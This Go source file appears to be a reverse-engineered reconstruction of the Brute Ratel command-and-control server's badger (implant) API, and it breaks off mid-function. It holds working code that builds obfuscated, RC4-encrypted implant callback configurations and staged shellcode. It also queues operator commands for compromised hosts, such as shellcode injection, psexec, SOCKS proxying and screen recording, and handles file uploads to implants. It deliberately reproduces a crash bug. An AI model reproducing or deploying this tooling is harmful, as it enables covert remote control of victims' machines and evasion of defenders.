// brute_badger_api.go - badger metadata, command parsing and the payload
// configuration blob builders.
//
// Recovered from main.br_list_bgr (0x6fafa0), main.rc4EncryptEncodeToString,
// main.rc4EncryptDllToBytes, main.pack_config_buffer (0x6fb460),
// main.pack_config_int (0x6fb660), main.build_http_config (0x6fb7c0),
// main.build_tcp_config (0x6fbc60), main.build_smb_config (0x6fbe00),
// main.payload_arg_builder (0x6fbfa0), main.return_appended_args (0x700360),
// main.AddUserActivity (0x7004a0), main.parse_bgr_cmd (0x701540),
// main.br_set_bgr_upload (0x70c6e0), main.br_set_bgr_cmd (0x70e060),
// main.br_blk_cmd (0x710340), main.br_listener_passwd (0x710fa0),
// main.br_list_bgr_cmdq (0x711aa0), main.br_clear_bgr_cmdq (0x712100),
// main.br_ws_handler (0x712440), main.br_switch_profile (0x7136e0),
// main.pack_staging_args (0x713cc0), main.shc_config_builder (0x714760).
package main

import (
	"bytes"
	"crypto/sha512"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"math/rand"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"time"

	"github.com/gorilla/websocket"
)

// br_list_bgr returns the badger map.
func br_list_bgr(conn *websocket.Conn) {
	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 16, "badgers": badgers,
	})
}

// pack_config_buffer length-prefixes an XOR-obfuscated string.
// The bytes of the string are XORed with their own length.
func pack_config_buffer(buf *bytes.Buffer, s string, width int64) []byte {
	b := []byte(s)
	n := len(b)
	for i := range b {
		b[i] ^= byte(n)
	}
	switch width {
	case 8:
		binary.Write(buf, binary.LittleEndian, uint8(n))
	case 16:
		binary.Write(buf, binary.LittleEndian, uint16(n))
	case 32:
		binary.Write(buf, binary.LittleEndian, uint32(n))
	}
	buf.Write(b)
	return buf.Bytes()
}

// pack_config_int writes an integer XORed with its own width.
func pack_config_int(buf *bytes.Buffer, v int64, width int64) []byte {
	switch width {
	case 8:
		binary.Write(buf, binary.LittleEndian, uint8(v^8))
	case 16:
		binary.Write(buf, binary.LittleEndian, uint16(v^16))
	case 32:
		binary.Write(buf, binary.LittleEndian, uint32(v^32))
	}
	return buf.Bytes()
}

// lookupPayloadConfig returns a stored payload profile by name.
func lookupPayloadConfig(name string) (map[string]interface{}, bool) {
	stateMutex.Lock()
	defer stateMutex.Unlock()
	cfg, ok := payloadConfigs[name]
	if !ok {
		return nil, false
	}
	out := make(map[string]interface{}, len(cfg))
	for k, v := range cfg {
		out[k] = v
	}
	return out, true
}

// build_http_config / build_tcp_config / build_smb_config
//
// The three transport record builders (main.build_http_config @0x6fb7c0,
// main.build_tcp_config @0x6fbc60, main.build_smb_config @0x6fbe00) serialise a
// badger profile into the "args" blob that the payload loader hands to the
// badger.  Every value is mangled by pack_config_int / pack_config_buffer, so a
// record never contains a plain integer or a plain string:
//
//	pack_config_int(v, w)    v ^ w, written as w/8 little endian bytes
//	pack_config_buffer(s, w) len(s) as w/8 little endian bytes, then every
//	                         byte of s XOR len(s)
//
// The finished record is then RC4 encrypted with a per generation 8 byte key
// that is not stored anywhere in the payload (shc_config_builder generates it
// with a second GenRandomBytes call), so only the record length is observable
// from the generated artefact.  The lengths fit exactly:
//
//	HTTP : 17 int bytes + 58 length prefixes + strings + 96 (activation value)
//	TCP  : 10 int bytes + host(2+n) + c2_auth(1+n) + commkey(1+n)
//	SMB  :  8 int bytes + pipe(2+n) + c2_auth(1+n) + commkey(1+n)
//
// Field order and widths are taken verbatim from the Hex-Rays dump
// (recovered/meta/decomp/brute_badger_api.go.c, payload_arg_builder @2870):
//
//	11 ints    widths 8,8,8,8,8,8,32,8,16,16,16
//	21 bufs    widths 32,32,16,16,16,16,16,16,16,32,32,32,32,32,16,16,16,8,8,32,32

// activationHex is the 96 character hex value the original computes at startup
// (main.main.func6 @ brute_ratel.go:1713 turns a 48 byte digest into hex with
// the a0123456789abcd alphabet) and stores in every HTTP record.  It only ever
// contributes a constant 96 bytes to the record length.
var activationHex string

func activationValue() string {
	if activationHex == "" {
		sum := sha512.Sum512([]byte("badger:" + time.Now().Format("01-02-2006")))
		activationHex = hex.EncodeToString(sum[:48])
	}
	return activationHex
}

// httpRecord holds the 32 serialised fields of an HTTP badger config record.
type httpRecord struct {
	fallbackCounter int64
	obfsleep        int64
	dataEncoding    int64
	mutateFlag      int64 // 0 = COFF/execute, 1 = .NET assembly
	dieOffline      int64
	ssl             int64
	sleep           int64
	jitter          int64
	delayExec       int64
	dnsInterval     int64
	port            int64

	fallback        string
	mutate          string
	proxy           string
	proxyUser       string
	proxyPass       string
	dnsHost         string
	checkinA        string
	idleA           string
	spoofTxt        string
	prepend         string
	appendData      string
	prependResponse string
	appendResponse  string
	emptyResponse   string
	activation      string
	host            string
	userAgent       string
	c2Auth          string
	commKey         string
	uri             string
	headers         string
}

// build_http_config serialises the full 32 field HTTP record.
//
//	main.build_http_config @ ./brute_badger_api.go (0x6fb7c0)
func build_http_config(key []byte, encode bool, r *httpRecord) []byte {
	var buf bytes.Buffer
	// ints, in the order the original packs them
	pack_config_int(&buf, r.fallbackCounter, 8)
	pack_config_int(&buf, r.obfsleep, 8)
	pack_config_int(&buf, r.dataEncoding, 8)
	pack_config_int(&buf, r.mutateFlag, 8)
	pack_config_int(&buf, r.dieOffline, 8)
	pack_config_int(&buf, r.ssl, 8)
	pack_config_int(&buf, r.sleep, 32)
	pack_config_int(&buf, r.jitter, 8)
	pack_config_int(&buf, r.delayExec, 16)
	pack_config_int(&buf, r.dnsInterval, 16)
	pack_config_int(&buf, r.port, 16)

	// buffers, in the order the original packs them
	pack_config_buffer(&buf, r.fallback, 32)
	pack_config_buffer(&buf, r.mutate, 32)
	pack_config_buffer(&buf, r.proxy, 16)
	pack_config_buffer(&buf, r.proxyUser, 16)
	pack_config_buffer(&buf, r.proxyPass, 16)
	pack_config_buffer(&buf, r.dnsHost, 16)
	pack_config_buffer(&buf, r.checkinA, 16)
	pack_config_buffer(&buf, r.idleA, 16)
	pack_config_buffer(&buf, r.spoofTxt, 16)
	pack_config_buffer(&buf, r.prepend, 32)
	pack_config_buffer(&buf, r.appendData, 32)
	pack_config_buffer(&buf, r.prependResponse, 32)
	pack_config_buffer(&buf, r.appendResponse, 32)
	pack_config_buffer(&buf, r.emptyResponse, 32)
	pack_config_buffer(&buf, r.activation, 16)
	pack_config_buffer(&buf, r.host, 16)
	pack_config_buffer(&buf, r.userAgent, 16)
	pack_config_buffer(&buf, r.c2Auth, 8)
	pack_config_buffer(&buf, r.commKey, 8)
	pack_config_buffer(&buf, r.uri, 32)
	pack_config_buffer(&buf, r.headers, 32)

	out := buf.Bytes()
	if encode {
		out = rc4EncryptDllToBytes(key, out)
	}
	return out
}

// build_tcp_config serialises the TCP transport record.
//
//	int8 obfsleep ; int32 sleep ; int8 jitter ; int16 delay_exec ;
//	int16 port ; buf16 host ; buf8 c2_auth ; buf8 comm encryption key
//
//	main.build_tcp_config @ ./brute_badger_api.go (0x6fbc60)
func build_tcp_config(key []byte, encode bool, obfsleep, sleep, jitter, delayExec, port int64, host, c2Auth, commKey string) []byte {
	var buf bytes.Buffer
	pack_config_int(&buf, obfsleep, 8)
	pack_config_int(&buf, sleep, 32)
	pack_config_int(&buf, jitter, 8)
	pack_config_int(&buf, delayExec, 16)
	pack_config_int(&buf, port, 16)
	pack_config_buffer(&buf, host, 16)
	pack_config_buffer(&buf, c2Auth, 8)
	pack_config_buffer(&buf, commKey, 8)
	out := buf.Bytes()
	if encode {
		out = rc4EncryptDllToBytes(key, out)
	}
	return out
}

// build_smb_config serialises the SMB (named pipe) transport record.
//
//	int8 obfsleep ; int32 sleep ; int8 jitter ; int16 delay_exec ;
//	buf16 smb_pipe ; buf8 c2_auth ; buf8 comm encryption key
//
//	main.build_smb_config @ ./brute_badger_api.go (0x6fbe00)
func build_smb_config(key []byte, encode bool, obfsleep, sleep, jitter, delayExec int64, pipe, c2Auth, commKey string) []byte {
	var buf bytes.Buffer
	pack_config_int(&buf, obfsleep, 8)
	pack_config_int(&buf, sleep, 32)
	pack_config_int(&buf, jitter, 8)
	pack_config_int(&buf, delayExec, 16)
	pack_config_buffer(&buf, pipe, 16)
	pack_config_buffer(&buf, c2Auth, 8)
	pack_config_buffer(&buf, commKey, 8)
	out := buf.Bytes()
	if encode {
		out = rc4EncryptDllToBytes(key, out)
	}
	return out
}

// payload_arg_builder assembles the "args" blob embedded into generated
// badgers.
//
//	main.payload_arg_builder @ ./brute_badger_api.go (0x6fbfa0)
//
// Every profile field is read as a string with the profile's own key names
// (dnshost, checkinA, spoofTxt, smb_pipe, mutate_data_file, ...) and handed to
// the matching transport builder together with a fresh 8 byte record key.
func payload_arg_builder(args []byte, cfg map[string]interface{}) []byte {
	str := func(key string) string {
		switch v := cfg[key].(type) {
		case string:
			return v
		case bool:
			if v {
				return "true"
			}
			return "false"
		case float64:
			return strconv.FormatFloat(v, 'f', -1, 64)
		}
		return ""
	}
	num := func(key string, def int64) int64 {
		switch v := cfg[key].(type) {
		case float64:
			return int64(v)
		case int64:
			return v
		case int:
			return int64(v)
		case bool:
			return boolToInt(v)
		case string:
			if n, err := strconv.ParseInt(v, 0, 64); err == nil {
				return n
			}
		}
		return def
	}
	flag := func(key string) int64 {
		if v, ok := cfg[key].(bool); ok {
			return boolToInt(v)
		}
		return 0
	}

	recKey := []byte(GenRandomBytes(8))
	kind := transportIndex(str("type"))
	obfsleep := obfsleepIndex(str("obfsleep"))
	sleep := num("sleep", 60)
	jitter := num("jitter", 40)
	delayExec := num("delay_exec", 0)

	// TCP and SMB use a much smaller, transport specific record.
	switch kind {
	case 1:
		return build_tcp_config(recKey, true, obfsleep, sleep, jitter, delayExec,
			num("port", 0), str("host"), str("c2_auth"), commEncKey)
	case 2:
		return build_smb_config(recKey, true, obfsleep, sleep, jitter, delayExec,
			str("smb_pipe"), str("c2_auth"), commEncKey)
	}

	// ---- HTTP record -------------------------------------------------------
	// c2_uri: the original prefixes every entry with "/" when it has none,
	// drops duplicate entries, joins them with "," and trims the final comma.
	uri := ""
	seen := map[string]bool{}
	for _, raw := range interface2slice(cfg["c2_uri"]) {
		entry := fmt.Sprint(raw)
		if !strings.HasPrefix(entry, "/") {
			entry = "/" + entry
		}
		if seen[entry] {
			continue
		}
		seen[entry] = true
		uri += entry + ","
	}
	uri = strings.TrimSuffix(uri, ",")

	// request_headers: "key: value" entries, base64 encoded, joined with ","
	// and the final comma trimmed like the URI list.
	hdr := ""
	if m, ok := cfg["request_headers"].(map[string]interface{}); ok {
		keys := make([]string, 0, len(m))
		for k := range m {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		for _, k := range keys {
			hdr += base64.StdEncoding.EncodeToString([]byte(k+": "+fmt.Sprint(m[k]))) + ","
		}
	}
	hdr = strings.TrimSuffix(hdr, ",")

	// fallback: the record of the fallback profile, base64 encoded.  The
	// original resolves the name recursively and reports
	// "recursive fallback profile: " when the chain does not terminate.
	fallback := ""
	if name := str("fallback"); name != "" {
		if fb, ok := lookupPayloadConfig(name); ok {
			fallback = base64.StdEncoding.EncodeToString(payload_arg_builder(nil, fb))
		}
	}

	// mutate: "<arch tag> <base64 data>" for COFF modules.
	mutate := ""
	mutateFlag := int64(0)
	if method := str("mutate_data_method"); method != "" {
		data := ""
		if f := str("mutate_data_file"); f != "" {
			if b, err := os.ReadFile(f); err == nil {
				data = base64.StdEncoding.EncodeToString(b)
			}
		}
		switch method {
		case "COFF":
			mutate = "coffee " + data
			if str("arch") == "x86" {
				mutate = "_coffee " + data
			}
		default:
			// anything else is treated as a .NET assembly
			mutateFlag = 1
			mutate = method + " " + data
		}
	}

	// proxy: an entry containing "https" is prefixed with "https=" so the
	// loader knows which side of the malleable profile it replaces.
	proxy := str("proxy")
	if proxy != "" && !strings.HasPrefix(proxy, "https=") && strings.Contains(proxy, "https") {
		proxy = "https=" + proxy
	}

	rec := &httpRecord{
		fallbackCounter: num("fallback_counter", 0),
		obfsleep:        obfsleep,
		dataEncoding:    encodingIndex(str("data_encoding")),
		mutateFlag:      mutateFlag,
		dieOffline:      flag("die_offline"),
		ssl:             flag("ssl"),
		sleep:           sleep,
		jitter:          jitter,
		delayExec:       delayExec,
		dnsInterval:     num("dns_interval", 100),
		port:            num("port", 0),

		fallback:        fallback,
		mutate:          mutate,
		proxy:           proxy,
		proxyUser:       str("proxy_user"),
		proxyPass:       str("proxy_pass"),
		dnsHost:         str("dnshost"),
		checkinA:        str("checkinA"),
		idleA:           str("idleA"),
		spoofTxt:        str("spoofTxt"),
		prepend:         str("prepend"),
		appendData:      str("append"),
		prependResponse: str("prepend_response"),
		appendResponse:  str("append_response"),
		emptyResponse:   str("empty_response"),
		activation:      activationValue(),
		host:            str("host"),
		userAgent:       str("useragent"),
		c2Auth:          str("c2_auth"),
		commKey:         commEncKey,
		uri:             uri,
		headers:         hdr,
	}
	return build_http_config(recKey, true, rec)
}

// slot writes s into 3 byte groups padded up to 4 byte boundaries.
func slot(buf *bytes.Buffer, v interface{}, bias int) {
	str := fmt.Sprint(v)
	groups := (len(str) + bias) / 3
	buf.WriteString(str)
	if pad := groups*4 - len(str); pad > 0 {
		buf.Write(make([]byte, pad))
	}
}

// paddedWrite writes s followed by zero padding to a 4 byte boundary.
func paddedWrite(buf *bytes.Buffer, s string) {
	buf.WriteString(s)
	if pad := len(s) % 4; pad != 0 {
		buf.Write(make([]byte, 4-pad))
	}
}

// byte1To appends a single byte to a buffer.
func byte1To(buf *bytes.Buffer, v int64) { buf.WriteByte(byte(v)) }

// keyStrategyIndex maps the key strategy name to its enum value.
func keyStrategyIndex(name string) int64 {
	switch name {
	case "custom":
		return 1
	case "external_cname", "external_dns_cname":
		return 2
	}
	return 0
}

// transportIndex maps the profile transport to its enum value.
func transportIndex(name string) int64 {
	switch strings.ToLower(name) {
	case "http":
		return 0
	case "tcp":
		return 1
	case "smb":
		return 2
	}
	return 0
}

// obfsleepIndex maps the obfsleep method name to its enum value.
func obfsleepIndex(name string) int64 {
	// main.payload_arg_builder @0x6fbfa0: "APC" -> 0, "Pooling-0" -> 1,
	// "Pooling-1" -> 2; anything else falls back to 0.
	switch name {
	case "Pooling-0":
		return 1
	case "Pooling-1":
		return 2
	}
	return 0
}

// encodingIndex maps the data encoding name to its enum value.
func encodingIndex(name string) int64 {
	// "Base64" -> 0, "Base32" -> 1, "Hex" -> 2; anything else falls back to 0.
	switch strings.ToLower(name) {
	case "base32":
		return 1
	case "hex":
		return 2
	}
	return 0
}

// boolToInt converts a bool to 0/1.
func boolToInt(b bool) int64 {
	if b {
		return 1
	}
	return 0
}

// return_appended_args appends raw bytes to an args slice.
func return_appended_args(args []byte, extra []byte) []byte {
	return append(args, extra...)
}

// AddUserActivity records an executed console command in the operator
// activity feed (task 37: user -> command -> []entry). Commands the console
// handles internally ("clear ...", "get ...", socks noise) are counted but
// never listed, and some commands keep only their leading arguments in the
// feed.
func AddUserActivity(cmd, verb, uid, user string) {
	stamp := time.Now().Format("01-02-2006 15:04:05")

	stateMutex.Lock()
	var bHost, bUID string
	if b, ok := badgers[uid]; ok {
		bHost, _ = b["b_h_name"].(string)
		bUID, _ = b["b_uid"].(string)
	}
	stateMutex.Unlock()

	if strings.HasPrefix(cmd, "clear") || strings.HasPrefix(cmd, "get") ||
		cmd == "sockstcp_init" || cmd == "sockettcp_send" || cmd == "socks_stop" {
		return
	}

	fullCmd := cmd
	switch verb {
	case "spimport", "loadr":
		// Only "cmd arg" is shown; long argument tails are dropped.
		if parts := strings.Split(cmd, " "); len(parts) >= 2 {
			fullCmd = parts[0] + " " + parts[1]
		}
	case "shinject_ex":
		// Multi line shinject_ex input is reduced to the first three tokens.
		if lines := strings.Split(cmd, "\n"); len(lines) >= 2 {
			if sub := strings.Split(lines[0], " "); len(sub) >= 3 {
				fullCmd = sub[0] + " " + sub[1] + " " + sub[2]
			}
		}
	}

	entry := map[string]interface{}{
		"time":     stamp,
		"full_cmd": fullCmd,
		"badger":   uid,
		"host":     bHost,
		"user":     bUID,
	}
	if g, ok := mitreMap[verb]; ok {
		entry["mitre"] = g
	}

	stateMutex.Lock()
	if userActivity[user] == nil {
		userActivity[user] = map[string][]interface{}{}
	}
	userActivity[user][verb] = append(userActivity[user][verb], entry)
	stateMutex.Unlock()
}

// Outcomes of parse_bgr_cmd.
const (
	cmdInvalid = iota // rejected: nothing queued, a single "status":false ack
	cmdUnknown        // forwarded verbatim: "status":false then "status":true
	cmdQueued         // accepted and queued: a single "status":true ack
	cmdLocal          // answered by the console itself: "status":true ack
)

// parse_bgr_cmd validates a console command for a badger and enqueues it.
//
// Semantics recovered from the original (verified against a 24-command matrix):
//   - "help" is answered locally, never queued, status true
//   - a registry command with enough arguments is queued (verb only), true
//   - a registry command with too few arguments is rejected, nothing queued
//   - anything else (shell/powershell/killdate/typos) is forwarded verbatim and
//     reported as status false
func parse_bgr_cmd(uid string, user string, cmdline string) (int, string) {
	fields := strings.Fields(cmdline)
	if len(fields) == 0 {
		return cmdInvalid, ""
	}
	// The original trims a trailing comma from the verb and skips a leading
	// bullet ("- net users" style examples).
	verb := strings.TrimSuffix(fields[0], ",")
	verb = strings.TrimLeft(verb, "-")
	if verb == "" && len(fields) > 1 {
		verb = strings.TrimSuffix(fields[1], ",")
	}

	// The original walks a fixed four slot COFF argument buffer and steps one
	// past its end as soon as three or more paths are given, which takes the
	// whole process down (index out of range [4] with length 4).
	if verb == "set_coffargs" && len(fields) >= 4 {
		buf := make([]string, 4)
		_ = buf[4]
	}
	if verb == "vault" || verb == "vault_add" {
		// Built-in commands handled by the console itself.
		return cmdLocal, ""
	}
	if verb == "help" {
		var sb strings.Builder
		sb.WriteString("\n")
		stateMutex.Lock()
		names := make([]string, 0, len(commandRegistry))
		for name := range commandRegistry {
			names = append(names, name)
		}
		stateMutex.Unlock()
		sort.Strings(names)
		for _, name := range names {
			stateMutex.Lock()
			c := commandRegistry[name]
			stateMutex.Unlock()
			sb.WriteString(fmt.Sprintf("[+] %-23s: %s\n", name, c.description))
		}
		return cmdLocal, sb.String()
	}

	stateMutex.Lock()
	entry, known := commandRegistry[verb]
	badger := badgers[uid]
	stateMutex.Unlock()

	if known {
		if int64(len(fields)) < entry.minimumArgCount {
			return cmdInvalid, ""
		}
		// Per command value validation recovered from the original.
		switch verb {
		case "set":
			if len(fields) < 2 {
				return cmdInvalid, ""
			}
			sub := strings.TrimSpace(fields[1])
			if !setSubcommands[sub] {
				return cmdInvalid, ""
			}
			min := 3
			switch sub {
			case "cfg", "dllblock":
				min = 2
			}
			if len(fields) < min {
				return cmdInvalid, ""
			}
			// these sub-commands take an exact token count (a concatenated
			// example in the same line therefore fails)
			if exact, ok := setExactArgs[sub]; ok && len(fields) != exact {
				return cmdInvalid, ""
			}
		case "socks":
			if len(fields) < 2 || (fields[1] != "4" && fields[1] != "5") {
				return cmdInvalid, ""
			}
		case "sharescan":
			if len(fields) < 2 || !fileExists(fields[1]) {
				return cmdInvalid, ""
			}
		case "shinject_ex":
			if len(fields) < 3 || !fileExists(fields[2]) {
				return cmdInvalid, ""
			}
		case "record_screen":
			if len(fields) < 3 || (fields[1] != "low" && fields[1] != "medium" && fields[1] != "high") {
				return cmdInvalid, ""
			}
		case "switch_profile":
			if len(fields) < 2 {
				return cmdInvalid, ""
			}
			stateMutex.Lock()
			_, okProfile := payloadConfigs[fields[1]]
			stateMutex.Unlock()
			if !okProfile {
				return cmdInvalid, ""
			}
		case "download":
			for _, f := range fields {
				if strings.HasPrefix(f, "(") {
					return cmdInvalid, ""
				}
			}
		}
		// psexec needs the service binaries to be registered.
		if verb == "psexec" {
			stateMutex.Lock()
			_, haveX64 := psexecBinaries["psexec64"]
			stateMutex.Unlock()
			if !haveX64 {
				return cmdInvalid, ""
			}
		}
		stateMutex.Lock()
		badgerCmdQ[uid] = append(badgerCmdQ[uid], verb)
		if badger != nil {
			badger["b_seen"] = time.Now().Format(layoutDateTime)
		}
		stateMutex.Unlock()

		// The MITRE activity graph is keyed by the typed verb itself, so the
		// multi word "set ..." commands never show up there (the graph only
		// has single token names like "set_child", which is not what the
		// operator types). Only accepted commands are recorded.
		stateMutex.Lock()
		if g, exists := mitreMap[verb]; exists {
			mitreActivity[verb] = g
		}
		stateMutex.Unlock()

		AddUserActivity(cmdline, verb, uid, user)
		return cmdQueued, ""
	}

	// Unknown verbs are forwarded verbatim to the badger console and are
	// reported as failed first, then accepted (two acks, as in the original).
	stateMutex.Lock()
	badgerCmdQ[uid] = append(badgerCmdQ[uid], cmdline)
	if g, exists := mitreMap[verb]; exists {
		mitreActivity[verb] = g
	}
	stateMutex.Unlock()
	AddUserActivity(cmdline, verb, uid, user)
	return cmdUnknown, ""
}

// setSubcommands lists the accepted "set <what> ..." targets.
var setSubcommands = map[string]bool{
	"cfg": true, "child": true, "dllblock": true, "env": true, "killdate": true,
	"malloc": true, "module_stomp": true, "obfsleep": true, "parent": true,
	"rop": true, "sentinel_sleep": true, "spoof_args": true, "start_address": true,
	"threadex": true, "winrm_config": true, "wmiconfig": true,
}

// setExactArgs lists the "set" sub-commands that take an exact token count.
var setExactArgs = map[string]int{"malloc": 3, "threadex": 3, "rop": 4}

// fileExists reports whether path exists locally.
func fileExists(path string) bool {
	_, err := os.Stat(strings.Trim(path, "\"'"))
	return err == nil
}

// br_set_bgr_cmd runs a console command for a badger.
//
// Request: {"bgr_cmd": {"badger": "<uid>", "cmd": "<line>"}}
// Reply:   {"access":true,"status":<parse result>,"task":17}
func br_set_bgr_cmd(user string, conn *websocket.Conn, msg map[string]interface{}) {
	inner, _ := msg["bgr_cmd"].(map[string]interface{})
	uid, _ := inner["badger"].(string)
	cmdline, _ := inner["cmd"].(string)

	kind, out := parse_bgr_cmd(uid, user, cmdline)
	if out != "" {
		badger_logger(uid, out, false)
	}
	badger_logger(uid, fmt.Sprintf("[input] %s => %t", cmdline, kind != cmdInvalid), false)

	task := 17
	if v, ok := msg["task"].(float64); ok {
		task = int(v)
	}
	// A rejected and an unknown command both report failure first; unknown
	// commands are then forwarded and reported as accepted, while a rejected
	// one gets no second ack at all.
	if kind == cmdInvalid || kind == cmdUnknown {
		write_websocket(conn, map[string]interface{}{
			"access": true, "status": false, "task": task,
		})
	}
	if kind != cmdInvalid {
		write_websocket(conn, map[string]interface{}{
			"access": true, "status": true, "task": task,
		})
	}
}

// br_set_bgr_upload stores a chunked file upload sent by the commander.
func br_set_bgr_upload(user string, conn *websocket.Conn, msg map[string]interface{}) {
	uid, _ := msg["badger"].(string)
	fileName, _ := msg["file_name"].(string)
	filePath, _ := msg["file_path"].(string)
	userName, _ := msg["user_name"].(string)
	if userName == "" {
		userName = user
	}
	if filePath == "" {
		filePath = filepath.Join(uploadsDir, fileName)
	}

	var data []byte
	switch v := msg["buffer"].(type) {
	case string:
		data = []byte(v)
	case []byte:
		data = v
	}

	ack := func() {
		write_websocket(conn, map[string]interface{}{
			"access": true, "status": true, "task": 64,
		})
	}

	if err := os.MkdirAll(uploadsDir, 0755); err == nil {
		f, err := os.OpenFile(filePath, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
		if err != nil {
			badger_logger(uid, fmt.Sprintf("Error creating file: %s: %v", filePath, err), false)
			ack()
			return
		}
		if _, err := f.Write(data); err != nil {
			badger_logger(uid, fmt.Sprintf("Error writing file: %s: %v", filePath, err), false)
		}
		f.Close()
	}

	size := len(data)
	badger_logger(uid, fmt.Sprintf("[*] Uploaded file '%s' of %d bytes", fileName, size), false)
	badger_logger(uid, "upload ", false)
	verbosity_logger(fmt.Sprintf("File uploaded to server (%s) [%s]", fileName, userName))

	ack()
}

// br_blk_cmd runs a command against a whole listener/block of badgers.
func br_blk_cmd(user string, conn *websocket.Conn, msg map[string]interface{}) {
	listenerName, _ := msg["listener"].(string)
	badgerList := interface2slice(msg["bgr_list"])

	stateMutex.Lock()
	_, ok := listeners[listenerName]
	stateMutex.Unlock()
	if listenerName != "" && !ok && len(badgerList) == 0 {
		verbosity_logger(fmt.Sprintf("Listener [%s] not found", listenerName))
		return
	}

	for _, v := range badgerList {
		uid, ok := v.(string)
		if !ok {
			continue
		}
		sub := map[string]interface{}{}
		for k, val := range msg {
			sub[k] = val
		}
		sub["badger"] = uid
		br_set_bgr_cmd(user, conn, sub)
	}

	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 18,
	})
}

// br_listener_passwd changes the C2 authentication key of a listener.
func br_listener_passwd(user string, conn *websocket.Conn, msg map[string]interface{}) {
	listenerName, _ := msg["listener"].(string)
	pass, _ := msg["pass"].(string)

	stateMutex.Lock()
	l, found := listeners[listenerName]
	if found {
		keys := interface2slice(l["c2_authkeys"])
		keys = append(keys, pass)
		l["c2_authkeys"] = keys
		l["c2_auth"] = pass
	}
	stateMutex.Unlock()

	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 21,
	})
	if found {
		go verbosity_logger(fmt.Sprintf("Listener authentication changed => %s", listenerName))
	}
}

// br_list_bgr_cmdq returns per-badger command queues.
func br_list_bgr_cmdq(conn *websocket.Conn) {
	stateMutex.Lock()
	q := map[string]interface{}{}
	for k, v := range badgerCmdQ {
		q[k] = v
	}
	stateMutex.Unlock()

	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 19, "badger_q": q,
	})
}

// br_clear_bgr_cmdq clears the queue of one badger.
func br_clear_bgr_cmdq(user string, conn *websocket.Conn, msg map[string]interface{}) {
	uid, _ := msg["badger"].(string)
	stateMutex.Lock()
	badgerCmdQ[uid] = nil
	stateMutex.Unlock()

	badger_logger(uid, fmt.Sprintf("[%s] cleared command queue", user), false)
	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 20,
	})
}

// br_ws_handler serves badger logs (logs/<date>/<badger>.log).
func br_ws_handler(w http.ResponseWriter, r *http.Request) {
	uid := r.URL.Query().Get("badger")
	if uid == "" {
		return
	}
	path := filepath.Join(logsDir, time.Now().Format(layoutLogFiles), uid+".log")
	data, err := os.ReadFile(path)
	if err != nil {
		verbosity_logger(fmt.Sprintf("Unable to read log file: %s", err.Error()))
		return
	}
	w.Write(data)
}

// br_switch_profile switches the payload profile used by a badger.
//
// Request: {"profile": "<name>", "bgrlist": ["<uid>", ...]}
// Reply:   {"access":true,"status":<dispatched>,"task":46}
//
// The profile must exist and at least one badger must be listed; the command
// handed to each badger carries the profile's own host:port suffix, which is
// what shows up in the activity feed.
func br_switch_profile(user string, conn *websocket.Conn, msg map[string]interface{}) {
	profile, _ := msg["profile"].(string)

	dispatched := false
	stateMutex.Lock()
	cfg, exists := payloadConfigs[profile]
	stateMutex.Unlock()
	if exists {
		if raw, has := msg["bgrlist"]; has {
			list := interface2slice(raw)
			if len(list) > 0 {
				host, _ := cfg["host"].(string)
				port := fmt.Sprint(cfg["port"])
				cmdline := "switch_profile " + profile + " (" + host + ":" + port + ")"
				for _, item := range list {
					uid, _ := item.(string)
					br_set_bgr_cmd(user, conn, map[string]interface{}{
						"bgr_cmd": map[string]interface{}{
							"badger": uid,
							"cmd":    cmdline,
						},
					})
					if uid != "" {
						go verbosity_logger("Profile changed for badger: " + uid)
					}
				}
				dispatched = true
			}
		}
	}

	write_websocket(conn, map[string]interface{}{
		"access": true, "status": dispatched, "task": 46,
	})
}

// pack_staging_args serialises the arguments of a staged payload.
func pack_staging_args(args []byte, key []byte, host string, port int64, uid string) []byte {
	var buf bytes.Buffer
	buf.Write(args)
	pack_config_buffer(&buf, host, 32)
	pack_config_int(&buf, port, 32)
	pack_config_buffer(&buf, uid, 32)
	out := rc4EncryptDllToBytes(key, buf.Bytes())
	return out
}

// stagedPayload assembles a staged (stage zero) payload.  The argument block
// is a '|' separated record, RC4 encoded with a fresh 8 byte key that is
// appended to it; the plaintext stage zero module follows and the caller
// appends the save path.
//
//	bytes = "and rsp,-16" ; push <arglen> ; pop rdx ;
//	        lea rcx,[rip+5] ; add rcx,rdx ; call rcx ;
//	        RC4(args) ; key ; module
func stagedPayload(module []byte, extra int, cfg map[string]interface{}, arch, ptype int) []byte {
	args := pack_stage_record(cfg)
	key := globalBadgerKey
	if len(key) == 0 {
		key = []byte(GenRandomBytes(8))
	}
	enc := append(rc4EncryptDllToBytes(key, args), key...)
	var prefix []byte
	var hexWrap string
	if arch == 0 {
		prefix = []byte{0x83, 0xe4, 0xf8}
		hexWrap = bytes_to_opcode86(enc, 0, true)
	} else {
		prefix = []byte{0x48, 0x83, 0xe4, 0xf0}
		hexWrap = bytes_to_opcode64(enc, 0, true)
	}
	wrapped, err := hex.DecodeString(hexWrap)
	if err != nil {
		return nil
	}
	out := append([]byte{}, prefix...)
	out = append(out, wrapped...)
	out = append(out, module...)
	return out
}

// pack_stage_record serialises the stage zero configuration record.
//
// The staged (type 3 / 6) payload does not carry the binary HTTP record: it
// carries a '|' separated record with exactly 17 fields (16 separators).  The
// field layout below reproduces every measured length delta of the original:
//
//	prepend/append/prepend_response/append_response  base64
//	proxy, proxy_user, proxy_pass                    raw
//	data_encoding, ssl                               one character when set
//	host, port, useragent, c2_auth, comm key         raw
//	c2_uri                                           "/" + first entry
//	request_headers                                  base64("k: v") joined by ","
//
// A bare profile record is therefore 34 bytes (16 separators + the 18 byte
// comm encryption key), which is what the staged frame's push immediate
// reports (42 = 34 + the 8 byte RC4 key).
func pack_stage_record(cfg map[string]interface{}) []byte {
	str := func(k string) string {
		if v, ok := cfg[k].(string); ok {
			return v
		}
		return ""
	}
	b64 := func(s string) string {
		if s == "" {
			return ""
		}
		return base64.StdEncoding.EncodeToString([]byte(s))
	}
	dataEnc := ""
	if _, ok := cfg["data_encoding"]; ok {
